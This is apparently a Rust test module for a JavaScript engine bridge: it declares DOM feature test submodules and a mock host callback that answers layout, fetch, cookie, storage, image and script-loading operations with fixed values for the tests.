//! The bridge used from Rust alone, as FrogLight would: no .NET anywhere.

use super::*;
use std::ffi::CString;

/// Lone surrogates through the DOM, the host and the answers (the audit's M4).
mod wtf8;

/// Messages between a page and an iframe's page in a world of the host's.
mod frame_messages;

/// An opaque origin's page: no storage, no cookies, no caches (SecurityError, as Chromium's).
mod opaque_storage;

/// The memory a page's scripts may use, its workers' with it, and a site's grant of more (memory.rs).
mod memory_grant;

/// Web Animations (0867-animations.js).
mod web_animations;
mod where_from;

/// ARIA's attributes as properties of an element (03-html.js), against Chrome's list.
mod aria;

/// The console's text as V8 writes it, and LFJS_CONSOLE_DETAIL (07-window.js, 01-core.js's textOf).
mod console;

/// The nodes a page's script took out, freed once nothing reaches them (`Dom::reclaim`, 09-host.js's reclaimNodes).
mod reclaim;

/// The media elements, over a host whose players say what the tests make them say (src/media.js).
mod media_elements;

/// An `<img>` of another origin, asked for by the host once (dom/js/03-html.js).
mod foreign_images;
mod blob_images;
/// What a page's requests say of it, by its `<meta name=referrer>` and its elements' `referrerpolicy`.
mod referrer_policies;
mod svg_scripts;

/// Full screen (dom/js/0898-fullscreen.js).
mod fullscreen;

/// The CSS Font Loading API (dom/js/0899-fonts.js).
mod fonts;

/// The DOM's sources read for what would hand a bitmap's pixels to the page (dom/js/0864-canvas.js, Pixels).
mod pixel_sources;

/// getElementById and `#id` queries answered by the native DOM's id index, through every change a script makes.
mod id_index;

/// Live collections: right after every change, and not walked again at each step of a loop.
mod live_lists;

/// Module graphs that cannot be loaded, linked or run.
#[cfg(not(feature = "bellard"))]
mod module_graph;

/// A panic in a native function a script called (panics.rs).
mod panics;

/// The Intl of QuickJS's DOM (V8 has ICU's).
#[cfg(not(feature = "v8"))]
mod intl;
/// `document.currentScript` and what a script promised, as it is run (dom/js/09-host.js).
mod current_script;
/// Properties by their old names in an element's style (dom/js/03-html.js).
mod old_names;
mod shorthands;
/// A script that goes to a fragment of its page scrolls it there (dom/js/07-window.js).
mod fragments;
#[cfg(test)]
mod until_found;

/// The DOM's files share one function scope, where a second function of a name takes the first one's place without a word:
/// document.fonts' parseFont was the canvas's too, whose text was lost.
#[test]
fn no_function_of_the_dom_is_declared_twice() {
    let mut seen = std::collections::HashSet::new();
    let names = crate::DOM_SOURCE.lines().filter_map(|l| {
        let l = l.strip_prefix("  ")?;
        let l = l.strip_prefix("async ").unwrap_or(l).strip_prefix("function")?;
        l.trim_start_matches(['*', ' ']).split('(').next()
    });
    let twice: Vec<&str> = names.filter(|n| !seen.insert(*n)).collect();
    assert!(seen.len() > 500, "{} read", seen.len());
    assert!(twice.is_empty(), "{twice:?}");
}

/// A world with the DOM and a host that keeps the console and answers boxes.
struct World {
    js: *mut Lfjs,
    host: Box<HostState>,
}

#[derive(Default)]
struct HostState {
    console: Vec<String>,
    titles: Vec<String>,
    icons: Vec<String>,
    /// The user's answer to a script's box (`message`), None: nobody is there.
    message: Option<&'static str>,
    /// How many times the page read the clipboard, and what it asked the host to open.
    clipboard_reads: u32,
    opened: Vec<String>,
    /// Every operation the host was asked, and the navigations.
    ops: Vec<String>,
    /// The realm each operation came from, as the bridge tells the host (`lfjs_calling_realm`).
    realms: Vec<(String, i32)>,
    /// Each operation with what it carried.
    asked: Vec<(String, String)>,
    /// Its page is of a folder whose files a path from the root names too (`site.rooted`).
    rooted: bool,
    navigated: Vec<String>,
    /// A page laid out, by host id: `box` and `layout` answer where each element shows, the window's scroll and the
    /// scroll of the boxes around it counted, as the hosts do. Others get the fixed answers below.
    laid_out: std::collections::HashMap<&'static str, Laid>,
    /// Where the window (`null`) and each box are scrolled, as the host has them.
    scrolled: std::collections::HashMap<String, (f64, f64)>,
    /// A slider of 129 px along its lines and 16 across, 50 px from both edges of the viewport, as `slider` answers for it:
    /// whether its values go down (2 on lines turned to the left), and start at the right or the bottom.
    slider: Option<(u8, bool)>,
    /// `layout` answers given as they are, by host id, before the model's.
    raw_layout: std::collections::HashMap<&'static str, String>,
    /// The window and the boxes go on to the left and up of where they start: they scroll from below zero to 0.
    scrolls_back: bool,
    /// The host has no `layouts` answer.
    no_layouts: bool,
    /// The host takes the page's changes before it answers about the layout (`reflow`), as lilyframe-host does.
    reflows: bool,
    /// This page shown in an iframe (`frame`, as the hosts answer it): its viewport's origin, its visible part, the top
    /// viewport's size, in the top page; None: the top page. `raw_frame`: an answer as it is.
    frame: Option<[f64; 8]>,
    raw_frame: Option<String>,
    /// What the host was given to show in canvases, as it came: 'canvas.rgba' (the pixels as they are, after a line) or
    /// 'canvas' (in base64), which a host that refuses the first is given (`refuse_canvas_bytes`, as an older one).
    canvases: Vec<ShownCanvas>,
    refuse_canvas_bytes: bool,
    /// The canvases it was told left the page ('canvas.gone').
    canvases_gone: Vec<String>,
    /// An envelope (and its script's source) the host tries to give the world inside each of its calls, as a host
    /// answering script.load with a marker does; and what each try gave: (the realm that asked, lfjs_load_bytecode's
    /// status, lfjs_give_cached_script's).
    gives: Option<(Vec<u8>, String)>,
    given: Vec<(i32, c_int, c_int)>,
    /// What the desktop around the window gives the page (`desktop.available`, as lilyframe-host answers it); None:
    /// the host answers nothing (a host without a desktop: most of these tests').
    desktop: Option<&'static str>,
    /// What the host answers `css.supports` (lilyframe-host's `css_supports`, the compiler's); None: nothing, as a host
    /// without it.
    supports_answer: Option<&'static str>,
    /// The declarations the host refuses (`css.refused`, `property\nvalue`); None: it does not answer.
    refused_values: Option<&'static [&'static str]>,
    /// A page from the web's session's cookies, as lilyframe-host answers `cookie.get` for one (an Electron app's main
    /// process keeps them); `cookie.set` adds the cookie's pair. None: the host answers neither, as for any other page.
    web_cookies: Option<String>,
    /// The page's CSS transitions and animations as lilyframe-host lists them (`anim.list`); None: the host answers
    /// nothing, as one with none.
    anim_list: Option<String>,
    /// What it says of the rules' `animation-timeline` (`anim.driven`).
    anim_driven: bool,
    /// What the host says of a view transition (`vt.state`, `vt.step`); None: it draws none.
    view_transition: Option<[&'static str; 2]>,
    /// The types of the view transition the page before this one left it (`vt.arrived`).
    view_transition_from: Option<&'static str>,
    /// The site's files the host has, by their path under file:///site/ (the canvas images' tests): `fetch` answers
    /// their bytes (body64), typed by their extension, and `image.size` the size an image shows at, as lilyframe-host
    /// answers them (decode.rs; "0" for a file it lacks or one that is no image). With none, neither is answered.
    files: std::collections::HashMap<String, Vec<u8>>,
    /// How far the page's iframes are, all of them alike (`frame.loads`: 0 to 4, as lilyframe-host answers); None: no
    /// answer.
    frame_loads: Option<u8>,
    /// The text of every iframe's document of the page's origin (`frame.document`); None: no answer.
    frame_document: Option<&'static str>,
    /// The host tells no image's size (`image.size` unanswered: an older host, or an Electron app's own scheme).
    no_image_size: bool,
    /// The host tells which lazy images are near the window (`images.wait`, then `__lily_images_near`), as lilyframe-host does.
    tells_near: bool,
    /// The pictures of the web that are still to come (`image.coming`, as lilyframe-host answers it in a window that shows
    /// its page before them); None: the host does not answer.
    coming: Option<std::collections::HashSet<String>>,
    /// What `image.size` answers for a picture of the web, by what it is asked (`foreign_images`).
    web_sizes: std::collections::HashMap<String, String>,
    /// Files of `files` whose request ended elsewhere, by their path: the address `fetch` says it ended at (redirected,
    /// as an Electron app's main process answers a redirect).
    redirects: std::collections::HashMap<String, String>,
    /// What `image.put` was given to keep (address -> base64), as lilyframe-host's WebImages: `image.bytes` gives it back.
    kept_images: std::collections::HashMap<String, String>,
    /// Pictures of the web a page from the web's network answers later (`fetch.later`, then `fetch.answers`, as
    /// lilyframe-host asks an Electron app's main process for them), by address. Empty: the host answers no request
    /// later, as for any other page.
    web_pictures: std::collections::HashMap<String, Vec<u8>>,
    /// The host gives a body beside its answer when the request asks so (`raw`): its length after the answer, then
    /// `fetch.body` once, as lilyframe-host does.
    bodies_apart: bool,
    /// The host keeps the image of a request that asks so (`keep`) and tells its size, as lilyframe-host does.
    keeps_pictures: bool,
    /// Those bodies, by ticket, until they are taken.
    bodies: std::collections::HashMap<u64, Vec<u8>>,
    /// The items the host answers `storage.load` with (JSON), as an Electron app's window does; none: it keeps no storage.
    storage: Option<String>,
    /// The resolved values the host answers `computed` with, by `<element>\t<pseudo-element>`, each longhand's or custom
    /// property's ("" for one it does not have); one that is not here is not answered. Empty: an older host.
    computed: std::collections::HashMap<&'static str, Vec<(&'static str, &'static str)>>,
    /// The tickets `fetch.later` gave and not answered yet, with the address each is for.
    later: Vec<(u64, String)>,
    /// How many tickets `fetch.later` gave.
    later_given: u64,
    /// What `fetch.later` was asked, whole.
    later_asked: Vec<String>,
    /// A page from the web's scripts by their address, and whether each is still on its way (`script.coming`, as
    /// lilyframe-host answers it). Empty: the host has no such operation.
    web_scripts: std::collections::HashMap<String, (String, bool)>,
}

/// A canvas the host was given to show: by which operation, its host id, its bitmap's size, its RGBA pixels.
#[derive(Clone, Debug, PartialEq)]
struct ShownCanvas {
    op: &'static str,
    id: u32,
    w: u32,
    h: u32,
    rgba: Vec<u8>,
}

/// The canvas a host was given in an operation's argument ('canvas.rgba': "id w h", a line break, the bytes; 'canvas':
/// "id w h base64"), as lilyframe-host reads them (scripts.rs).
fn shown_canvas(op: &'static str, raw: &[u8]) -> ShownCanvas {
    let (head, rgba) = if op == "canvas.rgba" {
        let line = raw.iter().position(|&b| b == b'\n').expect("canvas.rgba: a head line");
        (std::str::from_utf8(&raw[..line]).unwrap().to_string(), raw[line + 1..].to_vec())
    } else {
        let text = std::str::from_utf8(raw).unwrap();
        let (head, b64) = text.rsplit_once(' ').expect("canvas: its pixels");
        (head.to_string(), media::unbase64(b64))
    };
    let n: Vec<u32> = head.split(' ').map(|p| p.parse().unwrap()).collect();
    ShownCanvas { op, id: n[0], w: n[1], h: n[2], rgba }
}

/// An element of the page laid out: its border box in the document, the box around it that scrolls it, how far it
/// scrolls itself (None: it does not scroll), and where a transformation draws its border box in the document (None:
/// where it is laid out).
#[derive(Clone, Copy)]
struct Laid {
    rect: [f64; 4],
    around: Option<&'static str>,
    scrolls: Option<f64>,
    drawn: Option<[f64; 4]>,
}

impl HostState {
    /// Where an element shows (its border box as laid out, then as drawn), the scroll around it counted.
    fn shown(&self, id: &str) -> Option<([f64; 4], [f64; 4], Laid)> {
        let laid = *self.laid_out.get(id)?;
        let (mut dx, mut dy) = self.scrolled.get("null").copied().unwrap_or_default();
        let mut around = laid.around;
        while let Some(a) = around {
            let (x, y) = self.scrolled.get(a).copied().unwrap_or_default();
            (dx, dy) = (dx + x, dy + y);
            around = self.laid_out[a].around;
        }
        let drawn = laid.drawn.unwrap_or(laid.rect);
        Some((
            [laid.rect[0] - dx, laid.rect[1] - dy, laid.rect[2], laid.rect[3]],
            [drawn[0] - dx, drawn[1] - dy, drawn[2], drawn[3]],
            laid,
        ))
    }
}

/// The name a script of `web_scripts` is asked by: as said, or without the word before a module's or a worker's (`module`, `own`) where the test
/// names it by its address alone.
fn web_name(state: &HostState, arg: &str) -> String {
    // (What its element says of the page, before its name: `referrer_policies`.)
    let arg = arg.strip_prefix("says ").and_then(|said| said.split_once('\n')).map_or(arg, |said| said.1);
    if state.web_scripts.contains_key(arg) { arg } else { arg.trim_start_matches("module+\n").trim_start_matches("module\n").trim_start_matches("own\n") }.to_owned()
}

/// The `layouts` answer for one element: what `layout` (or, without it, `box`) would say of it.
fn shown_in_layouts(state: &HostState, id: &str, around: bool) -> String {
    let (laid, drawn, flags) = match state.shown(id) {
        Some((laid, drawn, l)) => (laid, drawn, l.scrolls.is_some() as u8),
        None if id == "7" => ([0.0, 100.0, 200.0, 60.0], [0.0, 100.0, 200.0, 60.0], 1),
        None if id == "8" => ([10.0, 180.0, 30.0, 20.0], [10.0, 180.0, 30.0, 20.0], 0),
        None => ([10.0, 20.0, 30.0, 40.0], [10.0, 20.0, 30.0, 40.0], 0),
    };
    if around && flags == 0 {
        return "0".to_string();
    }
    let ([x, y, w, h], [dx, dy, dw, dh]) = (laid, drawn);
    format!("[{x},{y},{w},{h},{flags},0,0,0,0,{w},{h},{dx},{dy},{dw},{dh}]")
}

unsafe extern "C" fn host(user: *mut c_void, js: *mut Lfjs, op: *const c_char, op_length: usize, arg: *const c_char, arg_length: usize) -> c_int {
    let state = unsafe { &mut *(user as *mut HostState) };
    let op = unsafe { std::str::from_utf8(std::slice::from_raw_parts(op as *const u8, op_length)).unwrap() };
    let raw = if arg.is_null() || arg_length == 0 { &[][..] } else { unsafe { std::slice::from_raw_parts(arg as *const u8, arg_length) } };
    // A canvas's pixels as they are, after a line (09-host.js): bytes, not text.
    if op == "canvas.rgba" {
        state.ops.push(op.to_string());
        state.realms.push((op.to_string(), unsafe { lfjs_calling_realm(js) }));
        if !state.refuse_canvas_bytes {
            state.canvases.push(shown_canvas("canvas.rgba", raw));
            unsafe { lfjs_result(js, c"1".as_ptr(), 1) };
        }
        return 0;
    }
    let arg = std::str::from_utf8(raw).unwrap();
    let answer = match op {
        _ if {
            state.ops.push(op.to_string());
            state.realms.push((op.to_string(), unsafe { lfjs_calling_realm(js) }));
            state.asked.push((op.to_string(), arg.to_string()));
            if let Some((envelope, source)) = &state.gives {
                let realm = unsafe { lfjs_calling_realm(js) };
                let loaded = unsafe { lfjs_load_bytecode(js, envelope.as_ptr(), envelope.len()) };
                let cached = unsafe { lfjs_give_cached_script(js, source.as_ptr().cast(), source.len(), 0) };
                state.given.push((realm, loaded, cached));
            }
            false
        } => None,
        // (One the host keeps where it is.)
        "navigate" => {
            state.navigated.push(arg.to_string());
            Some(if arg.contains("kept.html") { "1" } else { "goes" }.to_string())
        }
        "fs.available" => Some("1".to_string()),
        // (A box the user takes a while to answer.)
        "message" => state.message.map(|answer| {
            std::thread::sleep(std::time::Duration::from_millis(150));
            answer.to_string()
        }),
        // (A text control's characters, each 10 px wide.)
        "edit.field" => crate::json::Json::parse(arg).ok().and_then(|a| a.array().first()?.num()).map(|x| ((x / 10.0).round() as i64).to_string()),
        // (Taken, as lilyframe-host takes them: frames.rs carries them to the other world; dropped, as it drops one
        // whose target origin is not the other window's.)
        "frame.post" | "frame.up" if arg.contains("\nhttps://refused.example\n") => Some("0".to_string()),
        "frame.post" | "frame.up" => Some("1".to_string()),
        "frame.find" if arg == "c-k" => Some("7\nsame\nhttps://net.test/w/b?k=1".to_string()),
        "frame.find" if arg == "other" => Some("8\nother\n".to_string()),
        "frame.find" => Some(String::new()),
        "frame.far" => Some("1".to_string()),
        // (The page two out has two iframes: the one this page is in, then one named `ad`.)
        "frame.out" => Some(match arg {
            "2\n" => "2",
            "2\n0" => "8\nin",
            "2\n1" | "2\nad" => "9\nother",
            _ => "",
        }.to_string()),
        "css.supports" => state.supports_answer.map(str::to_owned),
        "css.refused" => state.refused_values.map(|refused| refused.contains(&arg).to_string()),
        // An animation's values at its time (commitStyles), as lilyframe-host interpolates them.
        "anim.values" => Some(r#"{"opacity":"0.3"}"#.to_string()),
        "anim.list" => state.anim_list.clone(),
        "anim.driven" => Some(u8::from(state.anim_driven).to_string()),
        "vt.arrives" => state.view_transition_from.map(|_| "1".to_string()),
        "vt.leaves" => state.view_transition_from.map(|types| format!("+{types}")),
        "vt.arrived" => state.view_transition_from.take().map(|types| format!("+{types}")),
        "vt.state" => state.view_transition.map(|v| v[0].to_string()),
        "vt.step" => state.view_transition.map(|v| v[1].to_string()),
        "vt.ask" | "vt.changed" | "vt.show" | "vt.end" => state.view_transition.map(|_| "1".to_string()),
        "computed" => arg.rsplit_once('\t').and_then(|(of, name)| {
            let table = state.computed.get(of)?;
            if name.is_empty() {
                let members: Vec<String> = table.iter().filter(|(n, _)| !n.starts_with("--")).map(|(n, v)| format!("{n:?}:{v:?}")).collect();
                return Some(format!("{{{}}}", members.join(",")));
            }
            Some(format!("{:?}", table.iter().find(|(n, _)| *n == name).map_or("", |(_, v)| v)))
        }),
        "storage.load" => state.storage.clone(),
        "storage.set" => state.storage.as_ref().map(|_| "1".to_string()),
        "cookie.get" => state.web_cookies.clone(),
        "cookie.set" => state.web_cookies.as_mut().map(|jar| {
            let pair = arg.split_once('\n').map_or("", |(_, line)| line).split(';').next().unwrap_or("").trim();
            jar.push_str(&format!("; {pair}"));
            "1".to_string()
        }),
        // A file of the site the host has, as lilyframe-host's fetch_path answers it.
        "fetch" if state.files.keys().any(|name| arg.contains(&format!("\"file:///site/{name}\""))) => {
            let name = state.files.keys().find(|name| arg.contains(&format!("\"file:///site/{name}\""))).unwrap();
            let kind = match name.rsplit('.').next() {
                Some("png") => "image/png",
                Some("jpg") => "image/jpeg",
                Some("svg") => "image/svg+xml",
                _ => "application/octet-stream",
            };
            let ended = state.redirects.get(name).map_or_else(|| format!(r#""url":"file:///site/{name}""#), |to| format!(r#""url":"{to}","redirected":true"#));
            Some(format!(
                r#"{{"status":200,"statusText":"OK","headers":{{"content-type":"{kind}"}},"body64":"{}",{ended}}}"#,
                crate::image::base64(&state.files[name])
            ))
        }
        "image.size" if state.web_sizes.contains_key(arg) => state.web_sizes.get(arg).cloned(),
        // (An address and how it is asked for: of the web's pictures alone.)
        "image.size" if !state.files.is_empty() && !state.no_image_size && !arg.contains('\n') => {
            let file = arg.strip_prefix("/site/").and_then(|name| state.files.get(name));
            Some(match file {
                Some(bytes) => match crate::image::decode::info(bytes) {
                    Some(info) => format!("[{},{}]", info.width, info.height),
                    None if String::from_utf8_lossy(bytes).contains("<svg") => "[40,20,1]".to_string(),
                    None => "0".to_string(),
                },
                None => "0".to_string(),
            })
        }
        "image.coming" => state.coming.as_ref().map(|c| if c.contains(arg) { "1" } else { "0" }.to_string()),
        "images.wait" => state.tells_near.then(|| "1".to_string()),
        "image.put" => {
            let (url, b64) = arg.split_once('\n').unwrap_or((arg, ""));
            let info = crate::image::unbase64(b64.as_bytes()).and_then(|bytes| crate::image::decode::info(&bytes));
            state.kept_images.insert(url.to_string(), b64.to_string());
            Some(info.map_or("0".to_string(), |i| format!("[{},{}]", i.width, i.height)))
        }
        // (An answer's: its address, and on the next line whether CORS let it through.)
        "image.bytes" => state.kept_images.get(arg.split('\n').next().unwrap()).cloned(),
        "slider" => state.slider.map(|(down, back)| {
            let at: Vec<f64> = arg.split(',').skip(1).map(|v| v.parse::<f64>().unwrap() - 50.0).collect();
            let (along, across) = if down > 0 { (at[1], at[0]) } else { (at[0], at[1]) };
            format!("[{down},{},{},{},129]", back as u8, if back { 129.0 - along } else { along }, across - 8.0)
        }),
        // A page from the web's request of a picture of the web, sent to its network and answered at the next
        // `fetch.answers` (lilyframe-host's `fetch.later`, scripts.rs); None for an address it does not have.
        "fetch.later" if !state.web_pictures.is_empty() => {
            let url = state.web_pictures.keys().find(|u| arg.contains(&format!("\"url\":\"{u}\"")) || arg.contains(&format!("\"url\":\"{u}?"))).cloned();
            url.map(|url| {
                state.later_given += 1;
                state.later_asked.push(arg.to_string());
                let ticket = state.later_given;
                state.later.push((ticket, url));
                format!("{{\"ticket\":{ticket}}}")
            })
        }
        "fetch.answers" if !state.web_pictures.is_empty() => {
            let asked: Vec<u64> = arg.trim_matches(['[', ']']).split(',').filter_map(|t| t.trim().parse().ok()).collect();
            let (come, waiting): (Vec<_>, Vec<_>) = std::mem::take(&mut state.later).into_iter().partition(|(t, _)| asked.contains(t));
            state.later = waiting;
            let answers: Vec<String> = come
                .iter()
                .map(|(t, url)| {
                    let sized = state.keeps_pictures.then(|| crate::image::decode::info(&state.web_pictures[url])).flatten();
                    if let Some(size) = sized {
                        state.kept_images.insert(url.clone(), crate::image::base64(&state.web_pictures[url]));
                        return format!(r#"[{t},{{"status":200,"headers":{{}},"type":"opaque"}},null,[{},{}]]"#, size.width, size.height);
                    }
                    if state.bodies_apart {
                        if !url.ends_with("/lost") {
                            state.bodies.insert(*t, state.web_pictures[url].clone());
                        }
                        return format!(r#"[{t},{{"status":200,"statusText":"OK","headers":{{}}}},{}]"#, state.web_pictures[url].len());
                    }
                    let body = crate::image::base64(&state.web_pictures[url]);
                    format!(r#"[{t},{{"status":200,"statusText":"OK","headers":{{"content-type":"image/png"}},"body64":"{body}","type":"opaque"}}]"#)
                })
                .collect();
            Some(format!("[{}]", answers.join(",")))
        }
        "fetch.body" => {
            if let Some(body) = state.bodies.remove(&arg.parse().unwrap()) {
                unsafe extern "C" fn gone(owner: *mut c_void) {
                    BODIES_GONE.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                    drop(unsafe { Box::from_raw(owner.cast::<Vec<u8>>()) });
                }
                let mut body = Box::new(body);
                let (bytes, length) = (body.as_mut_ptr(), body.len());
                unsafe { lfjs_result_buffer(js, bytes, length, Some(gone), Box::into_raw(body).cast()) };
            }
            None
        }
        // A page from the web's request, which its network answers (redirected, as an Electron app's main process says).
        "fetch" if arg.contains("\"https://net.test/") => Some(r#"{"status":200,"statusText":"OK","headers":{"content-type":"text/plain"},"body":"ok","url":"https://net.test/final","redirected":true,"type":"basic"}"#.to_string()),
        "desktop.available" => state.desktop.map(str::to_owned),
        "dialog.open" | "dialog.save" | "shell.reveal" => Some("1".to_string()),
        "menu.set" if arg.contains("refused-by-the-host") => Some("{\"e\":\"the menu has no item\"}".to_string()),
        "menu.set" => Some("1".to_string()),
        "pty.available" => Some("{\"available\":true}".to_string()),
        "console" => {
            if arg.contains("spend-the-native-budget") {
                // The native operations' budget spent, the script's own not (its deadline is the world's): what a
                // native walk then does with it is seen alone.
                dom::set_native_budget(1);
                crate::cputime::tests::work(std::time::Duration::from_millis(5));
            } else if arg.contains("wait-without-a-processor") {
                // What a machine at work beside it, or asleep, does to a script: the wall's time goes by, not its thread's.
                std::thread::sleep(std::time::Duration::from_millis(400));
            } else if arg.contains("visit-the-other-world") {
                // Another world of this thread entered from this host call, and back at once: the native operations'
                // deadline the thread has then noted (that of the world around it), and the time past this world's
                // budget waited for when asked (its native operations then due to stop).
                let other = OTHER_WORLD.with(|o| o.get());
                let code = "1 + 1";
                unsafe { lfjs_eval(other, code.as_ptr().cast(), code.len(), c"other.js".as_ptr(), 0) };
                OTHER_LEFT.with(|d| d.set(Some(dom::native_deadline())));
                if arg.contains("then-wait-past-the-budget") {
                    crate::cputime::tests::work(std::time::Duration::from_millis(400));
                }
            } else if arg.contains("enter-the-other-world") {
                // Another world of this thread entered from this host call, as a host may.
                let other = OTHER_WORLD.with(|o| o.get());
                let code = "(() => { const t = Date.now(); while (Date.now() - t < 8000) {} return 'ran to its end' })()";
                let t = std::time::Instant::now();
                let status = unsafe { lfjs_eval(other, code.as_ptr().cast(), code.len(), c"other.js".as_ptr(), 0) };
                OTHER_RAN.with(|r| r.set(Some((status, t.elapsed()))));
            }
            state.console.push(arg.to_string());
            None
        }
        "canvas.gone" => {
            state.canvases_gone.push(arg.to_string());
            Some("1".to_string())
        }
        "canvas" => {
            state.canvases.push(shown_canvas("canvas", arg.as_bytes()));
            Some("1".to_string())
        }
        "title" => {
            state.titles.push(arg.to_string());
            None
        }
        "icons" => {
            state.icons.push(arg.to_string());
            None
        }
        "clipboard.read" => {
            state.clipboard_reads += 1;
            Some("secret".to_string())
        }
        "open" => {
            state.opened.push(arg.to_string());
            None
        }
        "box" if state.laid_out.contains_key(arg) => {
            let (_, [x, y, w, h], _) = state.shown(arg).unwrap();
            Some(format!("[{x},{y},{w},{h}]"))
        }
        // Its overflow as its style computes it (the core's number): auto for a box that scrolls, visible for the others.
        "overflow" if state.laid_out.contains_key(arg) => Some(if state.laid_out[arg].scrolls.is_some() { "3" } else { "0" }.to_string()),
        // Many elements in one question; a host whose `layout` is malformed (or that is told so) does not have it.
        "layouts" if state.raw_layout.is_empty() && !state.no_layouts => {
            let mut parts = arg.split(';');
            let (whole, around) = (parts.next().unwrap(), parts.next().unwrap());
            let band: Option<Vec<f64>> = parts.next().map(|band| band.split(',').map(|edge| edge.parse().unwrap()).collect());
            let far = |id: &str| match (&band, state.shown(id)) {
                (Some(band), Some((_, [x, y, w, h], _))) => x > band[2] || x + w < band[0] || y > band[3] || y + h < band[1],
                _ => false,
            };
            let one = |id: &str| if far(id) { "1".to_string() } else { shown_in_layouts(state, id, false) };
            let ids = |list: &'_ str| list.split(',').filter(|id| !id.is_empty()).map(str::to_string).collect::<Vec<_>>();
            let mut all: Vec<String> = ids(whole).iter().map(|id| one(id)).collect();
            all.extend(ids(around).iter().map(|id| shown_in_layouts(state, id, true)));
            Some(format!("[{}]", all.join(",")))
        }
        "reflow" if state.reflows => Some(String::new()),
        // A host's answer as it is, whatever it holds (the security tests' malformed ones).
        "layout" if state.raw_layout.contains_key(arg) => Some(state.raw_layout[arg].clone()),
        "frame" if state.raw_frame.is_some() => state.raw_frame.clone(),
        "frame" => state.frame.map(|f| format!("[{}]", f.map(|v| v.to_string()).join(","))),
        "layout" if state.laid_out.contains_key(arg) => {
            let ([x, y, w, h], [dx, dy, dw, dh], laid) = state.shown(arg).unwrap();
            let (sx, sy) = state.scrolled.get(arg).copied().unwrap_or_default();
            let max = laid.scrolls.unwrap_or(0.0);
            Some(format!(
                "[{x},{y},{w},{h},{},0,0,0,0,0,0,0,0,0,0,0,0,{w},{h},{w},{},{sx},{sy},-1,{},{},{dx},{dy},{dw},{dh}]",
                laid.scrolls.is_some() as u8,
                h + max,
                laid.rect[0],
                laid.rect[1]
            ))
        }
        // #outer (host id 7) a box 60 px tall that scrolls, #go (8) below its bottom in the layout; others anywhere.
        "box" => Some(match arg { "7" => "[0,100,200,60]", "8" => "[10,180,30,20]", _ => "[10,20,30,40]" }.to_string()),
        // #go on two lines, #outer in no box, the others as an older host answers.
        "rects" => match arg { "7" => Some("[]".to_string()), "8" => Some("[[10,180,20,10],[0,190,30,10]]".to_string()), _ => None },
        "layout" => (arg == "7").then(|| "[0,100,200,60,1,0,0,0,0,0,0,0,0,0,0,0,0,200,60,200,300,0,0,-1,0,100]".to_string()),
        // A scroll asked by a script: where it got, the window clamped at 1000, a box at how far it scrolls (50 for one
        // not laid out); kept.
        "scroll" => {
            let v: Vec<&str> = arg.trim_matches(['[', ']']).split(',').collect();
            let max = if v[0] == "null" { 1000.0 } else { state.laid_out.get(v[0]).and_then(|l| l.scrolls).unwrap_or(50.0) };
            let (least, most) = if state.scrolls_back { (-max, 0.0) } else { (0.0, max) };
            let (x, y) = (v[1].parse::<f64>().unwrap().clamp(least, most), v[2].parse::<f64>().unwrap().clamp(least, most));
            state.scrolled.insert(v[0].to_string(), (x, y));
            Some(format!("[{x},{y}]"))
        }
        // The style sheets of /sheets/ and the images of /img/ the host has: all but the missing ones. (A page from the web says
        // which is a sheet.)
        "resource.exists" if arg.trim_start_matches("sheet\n").starts_with("/sheets/") || arg.starts_with("/img/") => Some(if arg.contains("missing") { "0" } else { "1" }.to_string()),
        "frame.loads" => state.frame_loads.map(|n| format!("[{}]", vec![n.to_string(); arg.matches('[').count() - 1].join(","))),
        // (A page asked for at …/turned is sent on to …/there/.)
        "frame.document" => state.frame_document.map(|text| match arg.split_once("\"url\":\"").and_then(|(_, url)| url.split_once("/turned\"")) {
            Some((site, _)) => format!("2{site}/there/\n{text}"),
            None => format!("1{text}"),
        }),
        "script.coming" if !state.web_scripts.is_empty() => {
            let names: Vec<String> = arg.trim_matches(['[', ']']).split(',').map(|n| web_name(state, n.trim_matches('"').replace("\\n", "\n").trim_start_matches("sheet\n"))).collect();
            Some(format!("[{}]", names.iter().map(|n| if state.web_scripts.get(n).is_some_and(|s| s.1) { "1" } else { "0" }).collect::<Vec<_>>().join(",")))
        }
        "script.load" if state.web_scripts.contains_key(&web_name(state, arg)) => {
            let arg = &web_name(state, arg);
            assert!(!state.web_scripts[arg].1, "{arg} asked for while it is on its way: the page would stand still");
            Some(state.web_scripts[arg].0.clone())
        }
        // (A page from the web's module says it is one.)
        "script.load" => match arg.trim_start_matches("module\n") {
            // (By its whole address: as a worker made from a blob names a script of its page's site.)
            "lib.js" | "file:///site/lib.js" => Some("var fromFile = 'loaded';".to_string()),
            "countUp.umd.js" => Some(include_str!("../tests/npm/countup.js-2.10.1/countUp.umd.js").to_string()),
            // A host that gave the world this script's envelope answers its marker instead of its source.
            "marked.js" => Some(format!("\0lfjsbc:{:016x}", unsafe { lfjs_source_hash(MARKED.as_ptr().cast(), MARKED.len()) })),
            "unmarked.js" => Some(format!("\0lfjsbc:{:016x}", 0x1234u64)),
            "/lib/counter.js" | "/C:/site/lib/counter.js" => Some(COUNTER_MODULE.to_string()),
            "/lib/app.js" | "/C:/site/lib/app.js" | "lib/app.js" => Some(APP_MODULE.to_string()),
            "/site/lib/counter.js" => Some(COUNTER_MODULE.to_string()),
            // A classic script in a folder whose import() reads against its own address (`./counter.js`: /site/lib/).
            "lib/importer.js" | "/site/lib/importer.js" => Some("globalThis.imported = import('./counter.js').then((m) => m.add());".to_string()),
            "/site/index.js" => Some(aot_import_source()),
            "../assets/entry.js" | "/site/assets/entry.js" => Some(ENTRY_MODULE.to_string()),
            _ => None,
        },
        // The site's folder, for a path from the root that names a file of it.
        "site.rooted" => (state.rooted && matches!(arg, "/lib/counter.js" | "/lib/app.js")).then(|| "file:///site".to_string()),
        _ => None,
    };
    if let Some(text) = answer {
        unsafe { lfjs_result(js, text.as_ptr().cast(), text.len()) };
    }
    0
}

/// Runs the ignored test `name` alone in a child process of this test binary, with `variable` set (without it the test
/// does nothing), and fails unless it passed.
pub(crate) fn passes_in_a_child(name: &str, variable: &str) {
    let exe = std::env::current_exe().unwrap();
    let out = std::process::Command::new(exe)
        .args(["--exact", name, "--ignored", "--nocapture", "--test-threads=1"])
        .env(variable, "1")
        .output()
        .unwrap();
    let text = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success() && text.contains("1 passed"),
        "the child process: {:?}\n{text}\n{}",
        out.status,
        String::from_utf8_lossy(&out.stderr)
    );
}

/// The code cache of this test process (src/code_cache.rs): a folder of its own, never the user's.
pub(crate) fn test_code_cache() -> std::path::PathBuf {
